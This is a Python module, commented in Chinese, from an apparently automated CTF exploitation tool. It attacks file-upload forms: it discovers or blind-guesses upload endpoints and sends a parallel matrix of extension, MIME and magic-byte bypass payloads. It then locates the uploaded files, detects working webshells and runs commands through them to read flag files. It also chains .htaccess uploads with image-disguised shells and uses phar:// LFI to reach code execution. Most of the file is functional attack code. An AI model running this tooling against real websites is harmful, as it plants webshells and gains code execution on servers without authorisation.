# -*- coding: utf-8 -*-
"""模块二: 文件上传 (UploadScanner)。

扩展名/MIME/魔术字节/空字节等绕过 → 回显直读或拿 shell → flag。
表单发现(含隐藏上传端点盲打) → 并行上传绕过矩阵 → 候选 URL 并发探测 →
一句话木马交接 rce 模块(可达/猜测分桶) → zip 木马走 phar:// LFI 链。
"""

from __future__ import annotations

import os
import re
import threading
from typing import Dict, List, Optional
from urllib.parse import urljoin, urlparse

import requests

from ..ctx import Ctx
from ..flags import find_flags
from ..htmlparse import Form, parse_forms
from ..http import enc_val, make_query
from ..payloads import (FAIL_WORDS, GIF_MAGIC, HTACCESS_CHAIN, OK_WORDS,
                        SCRIPT_TAG_DIRECT, SCRIPT_TAG_SHELL, UPayload,
                        gen_upload_payloads)
from ..wordlists import STATIC_ASSET_RX, UPLOAD_DIRS, UPLOAD_PAGES


# 上传回显里的裸路径提取(第三类渲染): 前导字符类刻意排除 ~=?#&<>"',
# 路径贴着 "here~ ./uplo4d/x.phtml" 这类标点时也能从真实起点切出。
ECHO_PATH_RX = re.compile(
    r"([A-Za-z0-9_.\-/%]+\.(?:php\w*|phtml|pht|phar|gif|png|jpe?g|htaccess|phps"
    r"|svg|jsp\w*|aspx?|cgi|ini))\b",
    re.I)

# 回显文件系统绝对路径(/var/www/html/upload/x.jpg)时的 webroot 前缀:
# 直接当 URL 路径拼会得到 /var/www/html/... 全 404, 剥掉 webroot 才是真 URL
WEBROOT_PREFIXES = ("/var/www/html", "/var/www", "/usr/share/nginx/html",
                    "/var/www/public", "/app", "/usr/local/apache2/htdocs",
                    "/var/www/default")


class UploadScanner:
    name = "upload"
    label = "文件上传"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self.origin = "{0.scheme}://{0.netloc}/".format(urlparse(self.cfg.url))
        self._generic: Optional[set] = None

    ERROR_MARKERS = ("traceback (most recent call last)", "fatal error:",
                     "stack trace:", "whoops.", "runtime error:")

    def _generic_bodies(self) -> set:
        """站点兜底页基线: 兜底路由/统一 404 页会让任意 URL 都回 200 同一页,
        候选文件响应与基线相同即视为文件不存在。"""
        if self._generic is None:
            bodies = set()
            home = self.ctx.cached(self.cfg.url)
            if home is not None and home.text:
                bodies.add(home.text)
            token = "oneshot_probe_%s" % os.urandom(4).hex()
            r = self.ctx.get(urljoin(self.origin, token))
            if r is not None and r.text:
                bodies.add(r.text)
            self._generic = bodies
        return self._generic

    def _is_generic(self, r: requests.Response) -> bool:
        text = r.text or ""
        if any(m in text[:2000].lower() for m in self.ERROR_MARKERS):
            return True
        return text in self._generic_bodies()

    # ---------- 表单发现 ----------
    def _discover_forms(self) -> List[Form]:
        forms: List[Form] = []
        seen = set()
        for page in UPLOAD_PAGES:
            if self.ctx.stopped:
                break
            url = urljoin(self.origin, page) if page.startswith("/") else urljoin(self.cfg.url, page)
            r = self.ctx.cached(url) if page in ("/", "/index.php", "/index.html") else self.ctx.get(url)
            if r is None or r.status_code != 200 or not r.text:
                continue
            self.ctx.feed(r.text, url)
            for f in parse_forms(r.text, url):
                if not f.file_field:
                    continue
                key = (urljoin(url, f.action or "").rstrip("/"), f.file_field)
                if key in seen:
                    continue
                seen.add(key)
                forms.append(f)
                self.log.info(f"发现上传表单: {f.method} {f.action or url} (字段 {f.file_field})")
        return forms

    # ---------- 上传 ----------
    def _send(self, form: Form, pay: UPayload) -> Optional[requests.Response]:
        action = urljoin(form.page_url or self.cfg.url, form.action or "")
        data = dict(form.fields)
        fname = pay.filename
        try:
            files = {form.file_field: (fname, pay.content, pay.ctype)}
            return self.ctx.post(action, data=data, files=files)
        except requests.RequestException:
            return None

    def _guess_urls(self, form: Form, pay: UPayload, resp: Optional[requests.Response]) -> List[str]:
        urls: List[str] = []
        fname = pay.filename.split("/")[-1]

        def add_path(p: str):
            base = self.origin if p.startswith("/") else (form.page_url or self.cfg.url)
            urls.append(urljoin(base, p))
            # 文件系统绝对路径回显: 剥 webroot 前缀再补一个 URL 候选
            # (/var/www/html/upload/x.jpg → /upload/x.jpg)
            for w in WEBROOT_PREFIXES:
                if p.startswith(w + "/"):
                    urls.append(urljoin(self.origin, p[len(w):] or "/"))
                    break

        def collect(text: str):
            for m in re.finditer(
                    r"""["'`]([A-Za-z0-9_\-./%~]+\.(?:php\w*|phtml|pht|phar|gif|png|jpe?g|htaccess|phps))["'`]""",
                    text or "", re.I):
                add_path(m.group(1))
            for m in re.finditer(r"""(?:src|href|url|path|file|pic|img)\s*[:=]\s*["']?([^"'>\s]+\.\w{2,6})""",
                                 text or "", re.I):
                p = m.group(1)
                if "/" in p or "." in p:
                    add_path(p)
            # 纯文本裸路径: 无引号无 key=value 的回显("Upload Success! Look here~
            # ./uplo4d/xx.phtml")。服务端常把文件重命名(md5), 响应路径是唯一线索,
            # 漏提取就只能按原名猜路径 → 全 404 → shell/直读跟进全落空。
            # 前导字符类不含 ~=?#&<>"' : 路径贴着这些标点时从真实起点切开
            for m in ECHO_PATH_RX.finditer(text or ""):
                add_path(m.group(1))

        if resp is not None:
            collect(resp.text)
            loc = resp.headers.get("Location", "")
            if loc:
                urls.append(urljoin(self.origin, loc))
        action = urljoin(form.page_url or self.cfg.url, form.action or "")
        action_dir = action.rsplit("/", 1)[0] + "/"
        urls.append(urljoin(action_dir, fname))
        for d in UPLOAD_DIRS:
            urls.append(urljoin(self.origin, d + fname))
            urls.append(urljoin(action_dir, d + fname))
        # 去重保序; 候选过多会拖慢每条载荷, 收敛到前 12 个最可能的位置;
        # 静态资产(视频/字体/样式)剔除——页面 <source>/<link> 资产不是上传
        # 落点, 200 达也不该进 shell 交接(见 wordlists.STATIC_ASSET_RX 实案)
        out, seen = [], set()
        for u in urls:
            u = u.split("#")[0]
            if u not in seen and not STATIC_ASSET_RX.search(u):
                seen.add(u)
                out.append(u)
        return out[:12]

    def _try_shell(self, url: str, base_text: str = "") -> bool:
        """探测并利用交互 shell 取 flag。"""
        if STATIC_ASSET_RX.search(url):
            return False            # 静态资产 URL 不可能是 shell, 不发起请求
        # 判定 shell 类型: eval 会算出 49, system 型执行 echo 原样输出
        probe = "echo 7*7;"
        for method in ("POST", "GET"):
            r = self._shell_req(url, method, probe)
            if r is None:
                continue
            body = r.text or ""
            if body == base_text:
                continue                # 输入未参与执行(静态文件/未解析)
            if "<?php" in body and "eval" in body:
                return False            # 被当静态文件下载
            if re.search(r"\b49\b", body):
                cmds = [
                    'echo file_get_contents("/flag");',
                    'echo @file_get_contents("/flag.txt");',
                    'system("cat /flag /flag.txt /home/ctf/flag flag 2>/dev/null");',
                    'system("find / -name flag* -maxdepth 3 2>/dev/null | head");',
                    'echo @file_get_contents("flag.php");',
                ]
                return self._run_cmds(url, method, cmds)
            if "7*7" in body:
                cmds = [
                    "cat /flag /flag.txt /home/ctf/flag flag 2>/dev/null",
                    "find / -name flag* -maxdepth 3 2>/dev/null | head",
                    "cat /var/www/html/flag.php 2>/dev/null",
                ]
                return self._run_cmds(url, method, cmds, style="cmd")
        return False

    def _shell_req(self, url: str, method: str, code: str) -> Optional[requests.Response]:
        try:
            if method == "POST":
                return self.ctx.post(url, data={"x": code})
            return self.ctx.get(url + ("&" if "?" in url else "?") + "x=" + enc_val(code))
        except requests.RequestException:
            return None

    def _try_phar_chain(self, url: str) -> bool:
        """上传 zip 木马后, 用已知 LFI 点以 phar:// include 执行 → RCE (LFI→RCE 链)。"""
        if not self.ctx.lfi_points:
            return False
        rel = urlparse(url).path.lstrip("/")
        if not rel:
            return False
        for param, sample in self.ctx.lfi_points:
            base = self.ctx.cached(sample)
            base_text = (base.text if base is not None else "") or ""
            for inner in ("shell", "shell.php"):
                for wrap in (f"phar://{rel}/{inner}", f"phar://./{rel}/{inner}",
                             f"zip://{rel}#{inner}", f"zip://./{rel}#{inner}"):
                    lfi_url = make_query(sample, param, wrap)
                    if self._try_shell(lfi_url, base_text):
                        self.ctx.add_finding(
                            self.label, "shell",
                            f"phar 链 RCE: {lfi_url}",
                            payload=f"{url} -> {wrap}")
                        return True
        return False

    def _run_cmds(self, url: str, method: str, cmds: List[str], style: str = "eval") -> bool:
        got = False
        for c in cmds:
            if self.ctx.stopped:
                break
            r = self._shell_req(url, method, c)
            if r is None:
                continue
            text = r.text or ""
            found = find_flags(text, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"webshell {url} <- {c}")
                got = True
            elif text.strip() and style == "cmd":
                self.log.detail(f"shell 输出({url}): {text.strip()[:120]}")
        return got

    # ---------- 顺序上传链 ----------
    def _rejected_resp(self, resp: Optional[requests.Response]) -> bool:
        """200 拒绝话术 / 4xx5xx / 错误页都算失败。"""
        if resp is None:
            return True
        if resp.status_code >= 400:
            return True
        text = resp.text or ""
        if any(m in text[:2000].lower() for m in self.ERROR_MARKERS):
            return True
        plain = re.sub(r"<(style|script)\b[^>]*>.*?</\1\s*>", " ", text,
                       flags=re.S | re.I)
        plain = re.sub(r"<[^>]+>", " ", plain)[:800].lower()
        return any(w in plain for w in FAIL_WORDS) and not any(w in plain for w in OK_WORDS)

    def _run_chains(self, form: Form) -> None:
        """顺序上传链: 配置文件先落盘改变解析行为, 再传图后缀马, 最后访问执行。

        并行绕过矩阵打不穿"两步组合"型(.htaccess + 图后缀马):
          ① 矩阵里 .htaccess 用默认 MIME, "必须 image/*"类校验直接拒;
          ② 马必须与配置同目录, 而目录常随会话变(md5(sessionid)),
            并行请求各持线程本地会话 → 目录不同 → 链必断。
        所以这里同会话串行: htaccess(图 MIME) → script-tag 图马 → 访问。
        """
        action = urljoin(form.page_url or self.cfg.url, form.action or "")
        ht = UPayload("chain-htaccess", ".htaccess", HTACCESS_CHAIN, "image/jpeg")
        resp = self._send(form, ht)
        if self._rejected_resp(resp):
            return
        self.log.ok(f".htaccess 链落盘: {action}")
        cands: List[str] = []
        shells = [
            UPayload("chain-gif-direct", "ch_a.gif", GIF_MAGIC + SCRIPT_TAG_DIRECT, "image/gif"),
            UPayload("chain-jpg-shell", "ch_b.jpg", GIF_MAGIC + SCRIPT_TAG_SHELL, "image/jpeg"),
        ]
        for pay in shells:
            if self.ctx.stopped:
                return
            r2 = self._send(form, pay)
            if r2 is None:
                continue
            found = find_flags(r2.text or "", self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"上传链响应 {pay.label}")
                return
            cands += self._guess_urls(form, pay, r2)
        for url in dict.fromkeys(cands):
            if self.ctx.stopped:
                return
            try:
                r3 = self.ctx.get(url)
            except requests.RequestException:
                continue
            if r3 is None or r3.status_code != 200:
                continue
            body = r3.text or ""
            self.ctx.feed(body, url)
            found = find_flags(body, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"上传链直读 {url}")
                self.ctx.add_finding(
                    self.label, "flag",
                    f".htaccess 上传链 RCE 直读 flag: {url}",
                    payload=".htaccess + " + url.rsplit("/", 1)[-1])
                return
            if "<?php" not in body[:64] and self._try_shell(url):
                self.ctx.add_finding(
                    self.label, "shell",
                    f".htaccess 上传链 webshell 可执行: {url}",
                    payload=".htaccess + " + url.rsplit("/", 1)[-1])
                return

    def _pay_desc(self, form, pay) -> str:
        """上传复盘串: 手法 | 上传点 | 文件名 | 载荷内容头 —— 出旗后照此可手搓复现。"""
        head = pay.content[:60].decode("utf-8", "replace").replace("\n", " ")
        return (f"{pay.label} | POST {form.action} 文件字段 {form.file_field or '?'}"
                f" | 文件 {pay.filename} | 内容: {head}")

    # ---------- 主流程 ----------
    def run(self) -> None:
        forms = self._discover_forms()
        if not forms:
            self.log.warn("未发现上传表单, 尝试盲打常见上传端点")
            forms = [Form(action="/upload.php", method="POST",
                          enctype="multipart/form-data",
                          fields={"submit": "upload"}, file_field="file",
                          page_url=self.cfg.url)]
            for extra in ("/upfile.php", "/file.php", "/up.php", "/image.php"):
                forms.append(Form(action=extra, method="POST",
                                  enctype="multipart/form-data",
                                  fields={"submit": "upload"}, file_field="file",
                                  page_url=self.cfg.url))
        payloads = gen_upload_payloads()
        # 去重(文件名+内容): 并行上传时同名文件会互相覆盖
        uniq, seen = [], set()
        for pay in payloads:
            key = (pay.filename, pay.content)
            if key in seen:
                continue
            seen.add(key)
            uniq.append(pay)
        payloads = uniq

        for form in forms:
            if self.ctx.stopped:
                return
            self._run_form(form, payloads)
            if not self.ctx.stopped:
                self._run_chains(form)

    def _run_form(self, form: Form, payloads: List[UPayload]) -> None:
        where = f"{form.method} {urljoin(form.page_url or self.cfg.url, form.action or '')}"
        total = len(payloads)
        self.log.info(f"上传绕过矩阵: {total} 个载荷 → {where} (并行)")
        done = [0]
        lock = threading.Lock()

        def job(pay: UPayload) -> None:
            try:
                if not self.ctx.stopped:
                    self._handle_payload(form, pay)
            except Exception as e:                      # 单载荷异常不拖垮整批
                self.log.detail(f"载荷 {pay.label} 异常: {e}")
            finally:
                with lock:
                    done[0] += 1
                    n = done[0]
                if n % 10 == 0 or n == total:
                    self.log.info(f"上传进度: {n}/{total} ({where})")

        # 相位看门狗(波次制 deadline): 全部载荷吃满单请求 timeout 属合法慢路径,
        # 只有真悬停(连接黑洞绕过单请求 timeout)才会在 deadline 后被放弃
        waves = -(-total // max(1, self.cfg.threads))
        deadline = 60.0 + 1.5 * waves * self.cfg.timeout
        self.ctx.http.run_batch([lambda p=p: job(p) for p in payloads],
                                workers=self.cfg.threads,
                                deadline_s=deadline, tag=f"upload-matrix")

    def _handle_payload(self, form: Form, pay: UPayload) -> None:
        resp = self._send(form, pay)
        if resp is None:
            return
        # 1) 响应里直接有 flag
        found = find_flags(resp.text or "", self.cfg.flag_policy)
        if found:
            for f in found:
                self.ctx.add_flag(f, f"上传响应 {pay.label}")
            return
        # 2) 错误页/明确失败(拒绝话术即使 200 也算失败——不少服务端用 200 返回
        #    "upload failed"; 4xx/5xx 错误页(含 traceback)同理, 兜底路由常把不存在
        #    的上传端点也接住回页)。关键词只看可见文本: 页面模板里的
        #    <style>/.error/<title>check</title> 之类页架字会假匹配。
        plain = re.sub(r"<(style|script)\b[^>]*>.*?</\1\s*>", " ", resp.text or "",
                       flags=re.S | re.I)
        plain = re.sub(r"<[^>]+>", " ", plain)[:800].lower()
        rejected = (
            resp.status_code >= 400
            or any(m in (resp.text or "")[:2000].lower() for m in self.ERROR_MARKERS)
            or (any(w in plain for w in FAIL_WORDS) and not any(w in plain for w in OK_WORDS))
        )
        if rejected:
            self.log.detail(f"拒绝: {pay.filename} ({pay.label}) status={resp.status_code}")
            return
        # 3) 访问上传文件: 候选 URL 并发探测, 再按优先级处理;
        #    与兜底页基线相同的响应视为文件不存在(不进 got, 也不交接 rce)
        urls = self._guess_urls(form, pay, resp)
        got: Dict[str, requests.Response] = {}
        for u, r in self.ctx.http.parallel_get(urls, workers=4):
            if r is not None and r.status_code == 200 and not self._is_generic(r):
                got[u] = r
        if (b"eval(" in pay.content or b"assert(" in pay.content
                or b"$_" in pay.content or b"`" in pay.content):
            # 一句话木马交接 rce 模块: 上传模块只试自己的参数(x), 其余密码参数/
            # 执行风格交给 rce 的参数矩阵补全。可达(响应已证实)与猜测分两桶存:
            # 并行上传下 append 顺序不可控, 只有分桶才能保证 rce 的 [:40] 截断
            # 先吃真实可达 URL, 不被同批的猜测路径挤掉
            self.ctx.shell_points.extend(u for u in urls if u in got)
            self.ctx.shell_guesses.extend(u for u in urls if u not in got)
        fname = pay.filename.split("/")[-1]
        exec_like = bool(re.search(r"\.(?:php\w*|phtml|pht|phar|asp|aspx|jsp|cgi)$",
                                   fname, re.I))
        for u in urls:
            r = got.get(u)
            if r is None:
                continue
            if self.ctx.stopped:
                return
            text = r.text or ""
            found = find_flags(text, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"上传文件回显 {u} ({pay.label})")
                # 同一表单上几十个直读型载荷都回显 flag 是同一个事实: 按表单去重
                if not self.ctx.add_finding(
                        self.label, "upload", f"上传成功并回显 flag: {u}",
                        payload=self._pay_desc(form, pay),
                        key=f"{self.label}:flag:{form.page_url}|{form.action}"):
                    self.log.detail(f"另一载荷同样回显 flag: {u} ({pay.label})")
                return
            if "<?php" in text and ("eval" in text or "system" in text):
                continue        # 源码被下载, 未解析
            # 空响应或可执行类文件名才值得探测 shell, 静态图片直接跳过
            if exec_like or not text.strip():
                if self._try_shell(u, text):
                    # 一次上传矩阵会命中一串等价 shell(同目录不同文件名):
                    # 按表单去重只报首条, 其余降级成 detail, 免报告灌 20+ 条
                    key = f"{self.label}:shell:{form.page_url}|{form.action}"
                    if not self.ctx.add_finding(
                            self.label, "shell", f"webshell 可执行: {u}",
                            payload=self._pay_desc(form, pay), key=key):
                        self.log.detail(f"另一可用 shell(同表单): {u} ({pay.label})")
                    return
            # zip 木马 + 已知 LFI 点 → phar:// include 链 RCE
            if pay.content[:2] == b"PK" and self._try_phar_chain(u):
                return
            # 魔术字节 + php 特征: 文件存在但没回显 flag 也记一笔
            # 仅当 URL 确实指向上传文件名才算, 避免把响应页里的静态资源
            # 链接(如 css/form.css 恒为 200)误报成上传成功
            if fname.lower() in u.lower():
                # 上传成功这一事实按表单上报一次即可, 载荷变体降级成 detail
                if not self.ctx.add_finding(
                        self.label, "upload",
                        f"文件疑似上传成功: {u} ({pay.label})",
                        payload=self._pay_desc(form, pay),
                        key=f"{self.label}:upload:{form.page_url}|{form.action}"):
                    self.log.detail(f"另一载荷同样落盘: {u} ({pay.label})")
                return
